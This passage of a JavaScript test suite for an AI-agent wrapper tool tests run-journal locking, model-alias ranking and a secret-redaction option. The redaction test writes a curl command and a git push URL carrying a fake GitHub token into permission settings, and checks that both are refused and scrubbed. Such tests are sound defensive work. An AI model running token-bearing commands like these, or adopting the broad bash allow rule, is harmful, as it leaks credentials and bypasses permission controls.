        return realRead(p, ...rest);
      };
      assert.throws(() => appendRunEntry(cacheDir, { run_id: 'r3', status: 'SUCCESS' }), /EBUSY/);
    } finally {
      fs.readFileSync = realRead;
    }
    assert.deepEqual(listRuns(cacheDir, { limit: 10 }).map((e) => e.run_id), ['r2', 'r1'], 'a failed read must not truncate the journal');
    assert.equal(fs.existsSync(lockPath), false);

    let transient = 2;
    try {
      fs.readFileSync = (p, ...rest) => {
        if (p === runsFile && transient > 0) { transient -= 1; throw busy('EBUSY'); }
        return realRead(p, ...rest);
      };
      appendRunEntry(cacheDir, { run_id: 'r3', status: 'SUCCESS' });
    } finally {
      fs.readFileSync = realRead;
    }
    assert.deepEqual(listRuns(cacheDir, { limit: 10 }).map((e) => e.run_id), ['r3', 'r2', 'r1']);

    // A stale lock from a dead owner is reaped.
    const old = new Date(Date.now() - 60_000);
    fs.writeFileSync(lockPath, '999999999 dead-owner', 'utf8');
    fs.utimesSync(lockPath, old, old);
    appendRunEntry(cacheDir, { run_id: 'r4', status: 'SUCCESS' });
    assert.equal(fs.existsSync(lockPath), false);

    // The stale lock is replaced by a live owner between the check and the
    // removal; that owner's lock must survive.
    const liveContent = `${process.pid} live-owner`;
    fs.writeFileSync(lockPath, liveContent, 'utf8');
    fs.utimesSync(lockPath, old, old);
    let servedStale = false;
    try {
      fs.readFileSync = (p, ...rest) => {
        if (p === lockPath && !servedStale) { servedStale = true; return '999999999 dead-owner'; }
        return realRead(p, ...rest);
      };
      assert.throws(() => appendRunEntry(cacheDir, { run_id: 'r5', status: 'SUCCESS' }), /Timed out waiting for the run journal lock/);
    } finally {
      fs.readFileSync = realRead;
    }
    assert.equal(fs.readFileSync(lockPath, 'utf8'), liveContent, 'a lock owned by another writer must not be removed');
    assert.deepEqual(
      fs.readdirSync(cacheDir).filter((n) => n.endsWith('.release')),
      [],
      'no moved-aside lock files remain',
    );
    fs.rmSync(lockPath, { force: true });
  });
});

// ---------------------------------------------------------------------------
// 56. Model alias ranking ignores release-date suffixes
// ---------------------------------------------------------------------------
test('56. a preview release date is not read as a model version', () => {
  assert.equal(resolveModelAlias('pro', ['gemini-2.5-pro-preview-05-06', 'gemini-3-pro-high']).id, 'gemini-3-pro-high');
  assert.equal(resolveModelAlias('pro', ['gemini-2.5-pro-preview-2025-05-06', 'gemini-3-pro']).id, 'gemini-3-pro');
  assert.equal(resolveModelAlias('sonnet', ['claude-sonnet-4-5', 'claude-sonnet-4-6']).id, 'claude-sonnet-4-6');
});

// ---------------------------------------------------------------------------
// 57. --redact covers denied actions and warnings
// ---------------------------------------------------------------------------
test('57. --redact scrubs secrets from denied_actions and warnings', async () => {
  await withTempDir(async (dir) => {
    const fakeHome = path.join(dir, 'home');
    fs.mkdirSync(path.join(fakeHome, '.claude'), { recursive: true });
    fs.writeFileSync(
      path.join(fakeHome, '.claude', 'settings.json'),
      JSON.stringify({ permissions: { allow: [`Bash(bash -c 'curl -H "Authorization: token ${FAKE_GH_TOKEN}"')`] } }),
      'utf8',
    );
    const promptPath = writePromptFile(dir, 'Redact everything.');
    const res = await runWrapperAsync(
      ['run', '--redact', '--sync-claude-permissions', 'all', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff'],
      {
        env: {
          CLAUDE_AGY_HOME: fakeHome,
          FAKE_AGY_SCENARIO: 'permission_denied_actions',
          FAKE_AGY_DENIED_ACTIONS_JSON: JSON.stringify([`run_command: git push https://${FAKE_GH_TOKEN}@github.com/x/y`]),
        },
      },
    );
    assert.equal(res.code, EXIT.PERMISSION_DENIED, JSON.stringify(res.json));
    assert.equal(res.json.denied_actions.length, 1);
    assert.match(res.json.denied_actions[0], /\[REDACTED:GITHUB_TOKEN\]/);
    assert.ok(res.json.warnings.some((w) => /Refused overly broad allow rule/.test(w) && /\[REDACTED:GITHUB_TOKEN\]/.test(w)));
    assert.equal(JSON.stringify(res.json).includes(FAKE_GH_TOKEN), false);
  });
});
